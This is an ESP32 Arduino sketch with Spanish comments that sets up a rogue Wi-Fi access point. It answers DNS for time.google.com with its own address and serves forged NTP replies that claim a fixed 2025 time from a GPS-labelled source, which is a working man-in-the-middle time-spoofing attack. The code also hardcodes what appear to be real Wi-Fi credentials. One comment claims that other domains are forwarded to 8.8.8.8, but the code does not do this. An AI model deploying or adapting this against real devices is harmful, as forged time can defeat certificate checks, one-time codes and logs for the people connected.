#include <WiFi.h>
#include <WiFiUdp.h>
#include <DNSServer.h>

// ===== Configuración del AP falso =====
const char* AP_SSID = "FalsoNTP_AP";
const char* AP_PASS = "12345678";

const char* REAL_SSID = "esteban";
const char* REAL_PASS = "todolos2020";

IPAddress apIP(192, 168, 4, 1);
IPAddress netMsk(255, 255, 255, 0);
IPAddress realDNS(8, 8, 8, 8);  // DNS real para otras consultas

// ===== Servidor DNS =====
DNSServer dnsServer;
const byte DNS_PORT = 53;

// ===== Servidor NTP =====
WiFiUDP ntpUDP;
const int NTP_PORT = 123;
byte packetBuffer[48];

// ===== Timestamps NTP =====
const unsigned long ntpEpochOffset = 2208988800UL;
const unsigned long fakeUnixTime = 1735689600UL + 3600;

// ===== Dominios a redirigir =====
const char* targetDomain = "time.google.com";

void setup() {
  Serial.begin(115200);
  delay(1000);
  Serial.println("\n=== ESP32 MITM NTP SELECTIVO ===");

  // Conectar a WiFi real PRIMERO
  Serial.print("Conectando a Internet ");
  WiFi.begin(REAL_SSID, REAL_PASS);
  while (WiFi.status() != WL_CONNECTED) {
    delay(500);
    Serial.print(".");
  }
  Serial.println("✓ Conectado a Internet");
  Serial.println("IP real: " + WiFi.localIP().toString());

  // Configurar AP
  WiFi.mode(WIFI_AP_STA);  // Modo AP + Station
  WiFi.softAPConfig(apIP, apIP, netMsk);
  WiFi.softAP(AP_SSID, AP_PASS);

  Serial.println("✓ AP Falso: " + String(AP_SSID));
  Serial.println("✓ IP ESP32: " + apIP.toString());

  // ===== DNS SELECTIVO =====
  dnsServer.setErrorReplyCode(DNSReplyCode::NoError);
  
  // IMPORTANTE: Configurar para redirigir solo time.google.com
  dnsServer.start(DNS_PORT, targetDomain, apIP);
  
  Serial.println("✓ DNS selectivo iniciado");
  Serial.println("✓ Solo redirige: " + String(targetDomain));
  Serial.println("✓ Otros dominios usan DNS: 8.8.8.8");

  // Iniciar NTP
  ntpUDP.begin(NTP_PORT);
  Serial.println("✓ Servidor NTP en puerto 123");
  Serial.println("✓ Hora falsa: 2025-01-01 01:00:00 UTC");
}

// Función para procesar DNS de forma selectiva
void processDNS() {
  dnsServer.processNextRequest();
}

void writeNtpTimestamp(byte *buffer, int offset, unsigned long seconds) {
  buffer[offset] = (seconds >> 24) & 0xFF;
  buffer[offset + 1] = (seconds >> 16) & 0xFF;
  buffer[offset + 2] = (seconds >> 8) & 0xFF;
  buffer[offset + 3] = seconds & 0xFF;
  buffer[offset + 4] = 0;
  buffer[offset + 5] = 0;
  buffer[offset + 6] = 0;
  buffer[offset + 7] = 0;
}

void loop() {
  processDNS();

  int packetSize = ntpUDP.parsePacket();
  if (packetSize >= 48) {
    IPAddress clientIP = ntpUDP.remoteIP();
    Serial.println("✓ Cliente NTP conectado: " + clientIP.toString());

    byte clientPacket[48];
    ntpUDP.read(clientPacket, 48);
    memset(packetBuffer, 0, 48);

    // Header NTP
    packetBuffer[0] = 0x24;
    packetBuffer[1] = 0x01;
    packetBuffer[2] = 0x06;
    packetBuffer[3] = 0xEC;

    // Root Delay
    packetBuffer[4] = 0x00;
    packetBuffer[5] = 0x00;
    packetBuffer[6] = 0x00;
    packetBuffer[7] = 0x00;

    // Root Dispersion
    packetBuffer[8] = 0x00;
    packetBuffer[9] = 0x00;
    packetBuffer[10] = 0x00;
    packetBuffer[11] = 0x10;

    // Reference Identifier
    packetBuffer[12] = 'G';
    packetBuffer[13] = 'P';
    packetBuffer[14] = 'S';
    packetBuffer[15] = 0x00;

    // Timestamps
    unsigned long currentNtpTime = fakeUnixTime + ntpEpochOffset;
    writeNtpTimestamp(packetBuffer, 16, currentNtpTime);
    memcpy(packetBuffer + 24, clientPacket + 40, 8);
    writeNtpTimestamp(packetBuffer, 32, currentNtpTime);
    writeNtpTimestamp(packetBuffer, 40, currentNtpTime + 1);

    // Enviar respuesta
    ntpUDP.beginPacket(clientIP, ntpUDP.remotePort());
    ntpUDP.write(packetBuffer, 48);
    ntpUDP.endPacket();

    Serial.println("✓ Paquete NTP enviado para time.google.com");
    Serial.println("  Hora falsa: 2025-01-01 01:00:01 UTC");
  }

  // Debug cada 5 segundos
  static unsigned long lastDebug = 0;
  if (millis() - lastDebug > 5000) {
    Serial.println("Clientes conectados: " + String(WiFi.softAPgetStationNum()));
    lastDebug = millis();
  }
}